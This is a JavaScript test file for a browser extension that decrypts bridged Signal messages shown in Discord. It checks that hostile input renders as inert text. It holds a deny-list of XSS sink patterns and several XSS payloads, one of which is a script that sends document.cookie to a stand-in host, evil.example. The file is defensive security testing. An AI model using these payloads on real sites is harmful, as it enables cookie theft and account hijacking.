'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');
const { SHARED_ENCRYPTION_KEY, SHARED_KEY_BUFFER, encryptEnvelope } = require('../bridge/crypto');
const extBg = require('../extension/background');

const EXT_DIR = path.resolve(__dirname, '..', 'extension');
const GUILD_ID = '123456789012345678';

test('static XSS audit: extension contains zero HTML/script injection sinks', () => {
  const files = ['background.js', 'content.js', 'popup.js', 'popup.html'];
  const forbiddenPatterns = [
    /\binnerHTML\b/,
    /\bouterHTML\b/,
    /\binsertAdjacentHTML\b/,
    /\bdocument\.write\b/,
    /\beval\s*\(/,
    /\bnew\s+Function\b/,
    /\bjavascript:/i,
    /\bsetTimeout\s*\(\s*['"`]/,
    /\bsetInterval\s*\(\s*['"`]/,
    /\bsrcdoc\b/i,
  ];

  for (const file of files) {
    const src = fs.readFileSync(path.join(EXT_DIR, file), 'utf8');
    for (const pattern of forbiddenPatterns) {
      assert.doesNotMatch(src, pattern, `${file} matched forbidden XSS sink ${pattern}`);
    }
  }

  const popupHtml = fs.readFileSync(path.join(EXT_DIR, 'popup.html'), 'utf8');
  assert.doesNotMatch(popupHtml, /\son[a-z]+\s*=/i, 'popup.html must not contain inline event handlers');
  assert.doesNotMatch(popupHtml, /<script(?![^>]*\bsrc="popup\.js")[^>]*>/i, 'popup.html must not contain inline scripts');
});

class StrictFakeElement {
  constructor(tagName) {
    const lowered = String(tagName).toLowerCase();
    if (['script', 'iframe', 'object', 'embed'].includes(lowered)) {
      throw new Error(`XSS guard: forbidden element <${lowered}> created`);
    }
    this.tagName = lowered.toUpperCase();
    this.children = [];
    this.attributes = new Map();
    this.parentElement = null;
    this._textContent = '';
    this._src = '';
    this._href = '';
    this.className = '';
    this.style = {};
    this.hidden = false;
    this.disabled = false;
    this.type = '';
    this.value = '';
    this.placeholder = '';
    this.maxLength = 0;
    this.controls = false;
    this.playsInline = false;
    this.alt = '';
    this.download = '';
    this.isConnected = true;
    this._shadow = null;
    this._classes = new Set();
    this.classList = {
      add: (...cls) => cls.forEach((c) => this._classes.add(c)),
      remove: (...cls) => cls.forEach((c) => this._classes.delete(c)),
      contains: (c) => this._classes.has(c),
      toggle: (c, force) => {
        if (force === undefined) {
          if (this._classes.has(c)) this._classes.delete(c);
          else this._classes.add(c);
        } else if (force) {
          this._classes.add(c);
        } else {
          this._classes.delete(c);
        }
      },
    };
  }

  get src() {
    return this._src;
  }
  set src(val) {
    const s = String(val);
    if (!s.startsWith('blob:')) {
      throw new Error(`XSS guard: non-blob src forbidden (${s})`);
    }
    this._src = s;
  }

  get href() {
    return this._href;
  }
  set href(val) {
    const s = String(val);
    if (!s.startsWith('blob:')) {
      throw new Error(`XSS guard: non-blob href forbidden (${s})`);
    }
    this._href = s;
  }

  get innerHTML() {
    throw new Error('XSS guard: innerHTML read forbidden');
  }
  set innerHTML(_) {
    throw new Error('XSS guard: innerHTML write forbidden');
  }
  get outerHTML() {
    throw new Error('XSS guard: outerHTML read forbidden');
  }
  set outerHTML(_) {
    throw new Error('XSS guard: outerHTML write forbidden');
  }
  insertAdjacentHTML() {
    throw new Error('XSS guard: insertAdjacentHTML forbidden');
  }

  get textContent() {
    if (this.children.length === 0) return this._textContent;
    return this.children.map((c) => c.textContent).join('');
  }
  set textContent(val) {
    this._textContent = String(val);
    this.children = [];
  }

  setAttribute(name, value) {
    if (/^on/i.test(name)) {
      throw new Error(`XSS guard: event attribute ${name} forbidden`);
    }
    if (/^(href|src)$/i.test(name) && /^\s*javascript:/i.test(String(value))) {
      throw new Error(`XSS guard: javascript: URL in ${name} forbidden`);
    }
    this.attributes.set(name, String(value));
  }

  getAttribute(name) {
    return this.attributes.has(name) ? this.attributes.get(name) : null;
  }

  appendChild(child) {
    child.parentElement = this;
    this.children.push(child);
    return child;
  }

  insertAdjacentElement(pos, elem) {
    if (pos !== 'afterend' || !this.parentElement) return;
    const idx = this.parentElement.children.indexOf(this);
    elem.parentElement = this.parentElement;
    this.parentElement.children.splice(idx + 1, 0, elem);
  }

  get nextElementSibling() {
    if (!this.parentElement) return null;
    const idx = this.parentElement.children.indexOf(this);
    return this.parentElement.children[idx + 1] || null;
  }

  get previousElementSibling() {
    if (!this.parentElement) return null;
    const idx = this.parentElement.children.indexOf(this);
    return idx > 0 ? this.parentElement.children[idx - 1] : null;
  }

  remove() {
    if (!this.parentElement) return;
    const idx = this.parentElement.children.indexOf(this);
    if (idx >= 0) this.parentElement.children.splice(idx, 1);
    this.parentElement = null;
    this.isConnected = false;
  }

  attachShadow(opts) {
    assert.equal(opts.mode, 'closed', 'Shadow DOM must be closed to isolate decrypted UI');
    this._shadow = new StrictFakeElement('shadow-root');
    return this._shadow;
  }

  addEventListener() {}
  focus() {}
}

test('dynamic XSS test: hostile Signal payloads render strictly as inert textContent inside closed Shadow DOM', async () => {
  const keyBuf = SHARED_KEY_BUFFER;
  const webKey = await extBg.importAesKey(SHARED_ENCRYPTION_KEY);

  const xssSender = 'Alice <img src=x onerror=alert(1)>';
  const xssQuote = '"><svg/onload=alert(2)>';
  const xssBody = '<script>fetch("https://evil.example/?c="+document.cookie)</script> javascript:alert(3)';

  const envelope = encryptEnvelope(
    {
      v: 1,
      d: 's2d',
      s: xssSender,
      t: 1734316322000,
      b: xssBody,
      q: { s: 'Bob <script>', b: xssQuote },
    },
    keyBuf,
    GUILD_ID
  );

  const root = new StrictFakeElement('html');
  const head = new StrictFakeElement('head');
  const body = new StrictFakeElement('body');
  const messageWrapper = new StrictFakeElement('div');
  const messageContent = new StrictFakeElement('div');
  messageContent.id = 'message-content-999';
  messageContent.setAttribute('id', 'message-content-999');
  messageContent.textContent = envelope;
  messageWrapper.appendChild(messageContent);
  body.appendChild(messageWrapper);
  root.appendChild(head);
  root.appendChild(body);

  const fakeDocument = {
    documentElement: root,
    head,
    body,
    createElement: (tag) => new StrictFakeElement(tag),
    createElementNS: (_ns, tag) => new StrictFakeElement(tag),
    getElementById: (id) => head.children.find((c) => c.id === id) || null,
    querySelector: () => null,
    querySelectorAll: (sel) => {
      if (sel === '[id^="message-content-"]') return [messageContent];
      if (sel === 'div[data-sb-card="1"]') {
        return messageWrapper.children.filter((c) => c.getAttribute('data-sb-card') === '1');
      }
      if (sel === '.sb-cipher-target') {
        return messageContent.classList.contains('sb-cipher-target') ? [messageContent] : [];
      }
      return [];
    },
    write() {
      throw new Error('XSS guard: document.write forbidden');
    },
  };

  const sandbox = {
    document: fakeDocument,
    location: { pathname: `/channels/${GUILD_ID}/555555555555555555` },
    window: { addEventListener() {} },
    requestAnimationFrame: (fn) => setTimeout(fn, 0),
    MutationObserver: class {
      observe() {}
      disconnect() {}
    },
    browser: {
      runtime: {
        onMessage: { addListener() {} },
        sendMessage: async (msg) => {
          if (msg.type === 'get-public-state') {
            return { guildId: GUILD_ID, enabled: true, configured: true };
          }
          if (msg.type === 'decrypt') {
            const payload = await extBg.decryptTokenWithKey(msg.token, msg.guildId, webKey);
            return { ok: true, payload };
          }
          return null;
        },
      },
    },
  };

  const contentSrc = fs.readFileSync(path.join(EXT_DIR, 'content.js'), 'utf8');
  vm.runInNewContext(contentSrc, sandbox);
  await new Promise((r) => setTimeout(r, 40));

  assert.equal(messageContent.classList.contains('sb-cipher-hidden'), true);
  const cardHost = messageContent.nextElementSibling;
  assert.ok(cardHost, 'Decrypted card host must be inserted after ciphertext node');
  assert.equal(cardHost.getAttribute('data-sb-card'), '1');
  assert.ok(cardHost._shadow, 'Card must use closed Shadow DOM');

  const renderedText = cardHost._shadow.textContent;
  assert.ok(renderedText.includes(xssSender), 'Sender payload rendered literally as text');
  assert.ok(renderedText.includes(xssQuote), 'Quote payload rendered literally as text');
  assert.ok(renderedText.includes(xssBody), 'Body payload rendered literally as text');
});

test('dynamic XSS test: SVG attachment (image/svg+xml) never renders inline <img> and offers inert download only', async () => {
  const keyBuf = SHARED_KEY_BUFFER;
  const webKey = await extBg.importAesKey(SHARED_ENCRYPTION_KEY);

  const svgBytes = new TextEncoder().encode('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>');
  const envelope = encryptEnvelope(
    {
      v: 1,
      d: 's2d',
      s: 'Mallory',
      t: 1734316322000,
      b: 'look at this',
      a: [{ f: 'att-0.sb1', n: 'evil<script>.svg', m: 'image/svg+xml', z: svgBytes.length }],
    },
    keyBuf,
    GUILD_ID
  );

  const root = new StrictFakeElement('html');
  const head = new StrictFakeElement('head');
  const body = new StrictFakeElement('body');
  const messageWrapper = new StrictFakeElement('li');
  messageWrapper.id = 'chat-messages-1';
  const messageContent = new StrictFakeElement('div');
  messageContent.id = 'message-content-999';
  messageContent.setAttribute('id', 'message-content-999');
  messageContent.textContent = envelope;
  const attLink = new StrictFakeElement('a');
  attLink.setAttribute('href', 'https://cdn.discordapp.com/attachments/1/2/att-0.sb1');
  messageWrapper.appendChild(messageContent);
  messageWrapper.appendChild(attLink);
  body.appendChild(messageWrapper);
  root.appendChild(head);
  root.appendChild(body);

  const fakeDocument = {
    documentElement: root,
    head,
    body,
    createElement: (tag) => new StrictFakeElement(tag),
    createElementNS: (_ns, tag) => new StrictFakeElement(tag),
    getElementById: (id) => head.children.find((c) => c.id === id) || null,
    querySelector: () => null,
    querySelectorAll: (sel) => {
      if (sel === '[id^="message-content-"]') return [messageContent];
      if (sel === 'div[data-sb-card="1"]') {
        return messageWrapper.children.filter((c) => c.getAttribute('data-sb-card') === '1');
      }
      if (sel === '.sb-cipher-target') {
        return messageContent.classList.contains('sb-cipher-target') ? [messageContent] : [];
      }
      return [];
    },
    write() {
      throw new Error('XSS guard: document.write forbidden');
    },
  };
  messageWrapper.querySelectorAll = (sel) => (sel === 'a[href]' ? [attLink] : []);
  body.querySelectorAll = (sel) => (sel === 'a[href]' ? [attLink] : []);

  const createdBlobs = [];
  const sandbox = {
    document: fakeDocument,
    location: { pathname: `/channels/${GUILD_ID}/555555555555555555` },
    window: { addEventListener() {} },
    Blob: class {
      constructor(parts, opts) {
        this.parts = parts;
        this.type = opts?.type;
        createdBlobs.push(this);
      }
    },
    URL: class extends URL {
      static createObjectURL() {
        return 'blob:https://discord.com/safe-id';
      }
      static revokeObjectURL() {}
    },
    requestAnimationFrame: (fn) => setTimeout(fn, 0),
    MutationObserver: class {
      observe() {}
      disconnect() {}
    },
    browser: {
      runtime: {
        onMessage: { addListener() {} },
        sendMessage: async (msg) => {
          if (msg.type === 'get-public-state') {
            return { guildId: GUILD_ID, enabled: true, configured: true };
          }
          if (msg.type === 'decrypt') {
            const payload = await extBg.decryptTokenWithKey(msg.token, msg.guildId, webKey);
            return { ok: true, payload };
          }
          if (msg.type === 'decrypt-attachment') {
            return { ok: true, bytes: svgBytes };
          }
          return null;
        },
      },
    },
  };

  const contentSrc = fs.readFileSync(path.join(EXT_DIR, 'content.js'), 'utf8');
  vm.runInNewContext(contentSrc, sandbox);
  await new Promise((r) => setTimeout(r, 50));

  const cardHost = messageContent.nextElementSibling;
  assert.ok(cardHost && cardHost._shadow);
  function collectTags(node, out = []) {
    out.push(node.tagName);
    for (const c of node.children || []) collectTags(c, out);
    return out;
  }
  const tags = collectTags(cardHost._shadow);
  assert.equal(tags.includes('IMG'), false, 'SVG must NEVER render inline as <img>');
  assert.equal(createdBlobs.length, 0, 'No inline blob created until user explicitly clicks Download');
  assert.ok(cardHost._shadow.textContent.includes('evil<script>.svg'));
  assert.ok(cardHost._shadow.textContent.includes('Download'));
});
